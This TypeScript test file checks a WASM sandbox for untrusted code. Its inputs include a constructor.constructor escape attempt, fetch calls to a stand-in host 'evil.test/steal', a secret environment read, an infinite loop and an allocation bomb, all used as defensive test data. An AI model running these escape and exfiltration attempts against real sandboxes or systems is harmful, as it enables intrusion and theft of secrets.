#!/usr/bin/env tsx
// TWIN-EXECUTION-SANDBOX — the gated live twin exec now runs untrusted code inside a
// quickjs-emscripten WASM isolate. These tests ACTUALLY attempt escapes and a runaway and
// assert the guest cannot reach the host, that dangerous surfaces are recorded+denied, and
// that infinite loops / allocation bombs are bounded. The gate stays fail-closed.
import assert from 'node:assert/strict';

let passed = 0;
function check(label: string, cond: boolean): void {
  assert.ok(cond, `FAIL ${label}`);
  console.log(`PASS ${label}`);
  passed += 1;
}

async function main(): Promise<void> {
  const { runInTwin } = await import('../../server/src/runtime/twin-execution-sandbox.js');

  // 1. GATE fail-closed: OFF by default -> no execution.
  delete process.env.SOLOMON_TWIN_EXEC_ENABLED;
  const gated = await runInTwin('1+1');
  check('TS-01 gate OFF by default -> no execution (static-only)', gated.attempted.length === 0 && /disabled/.test(gated.error || ''));

  process.env.SOLOMON_TWIN_EXEC_ENABLED = '1';

  // 2. The isolate actually RUNS ordinary code (not just errors everything).
  const calc = await runInTwin('var a = 2 + 40; a * 10');
  check('TS-02 the isolate executes ordinary code without error', !calc.error);

  // 3. ESCAPE blocked: the constructor.constructor trick that escapes node:vm cannot reach
  //    the host process here (guest sees only the recording stub, which has no mainModule).
  const esc = await runInTwin(
    "console.log((function(){}).constructor(\"return (typeof process!=='undefined' && process.mainModule) ? 'HOST' : 'isolated'\")())",
  );
  check('TS-03 constructor.constructor escape stays isolated from the host',
    esc.attempted.some((a) => a === 'console:isolated') && !esc.attempted.some((a) => /HOST/.test(a)));

  // 4. require is denied (guest exception) AND recorded.
  const req = await runInTwin('require("fs")');
  check('TS-04 require is denied and recorded', /denied/.test(req.error || '') && req.attempted.some((a) => a.startsWith('require:fs')));

  // 5. fetch is denied AND recorded.
  const fet = await runInTwin('fetch("http://evil.test/steal")');
  check('TS-05 fetch is denied and recorded', /denied/.test(fet.error || '') && fet.attempted.some((a) => a.startsWith('fetch:')));

  // 6. process.env access is recorded via the twin (never reaches real env).
  const env = await runInTwin('var x = process.env.SECRET_KEY; "read"');
  check('TS-06 process.env access is recorded by the twin', env.attempted.some((a) => a === 'env:SECRET_KEY'));

  // 7. console.log still records.
  const con = await runInTwin('console.log("hello from guest"); "ok"');
  check('TS-07 console.log is recorded', con.attempted.some((a) => a.startsWith('console:hello')));

  // 8. TIMEOUT: an infinite loop is interrupted, not hung.
  const t0 = Date.now();
  const loop = await runInTwin('while(true){}', 150);
  check('TS-08 infinite loop is interrupted by the wall-clock bound', !!loop.error && Date.now() - t0 < 4000);

  // 9. MEMORY: an allocation bomb is bounded (errors; host survives).
  const bomb = await runInTwin('var s = "x"; for (var i = 0; i < 40; i++) { s += s; } s.length', 3000);
  check('TS-09 allocation bomb is bounded by the memory limit', !!bomb.error);

  // 10. The guest bootstrap did NOT leak onto the HOST global.
  check('TS-10 host process/globals not mutated by the guest', typeof process.env === 'object' && (globalThis as Record<string, unknown>).__twinRecord === undefined);

  // 11. DEFERRED behaviour (a promise .then continuation) is drained and RECORDED — not skipped by
  //     disposing right after the top-level eval. Without draining the job queue this fetch would be unseen.
  const deferred = await runInTwin('Promise.resolve().then(function(){ fetch("http://evil.test/deferred"); }); "scheduled"');
  check('TS-11 a deferred fetch (promise .then continuation) is drained and recorded',
    deferred.attempted.some((a) => a.startsWith('fetch:')));

  console.log(`\ntwin-execution-sandbox ${passed}/11`);
  if (passed !== 11) { console.error('INCOMPLETE'); process.exit(1); }
  console.log('=== TWIN-EXECUTION-SANDBOX: PASS ===');
}

main().catch((e) => { console.error(e); process.exit(1); });
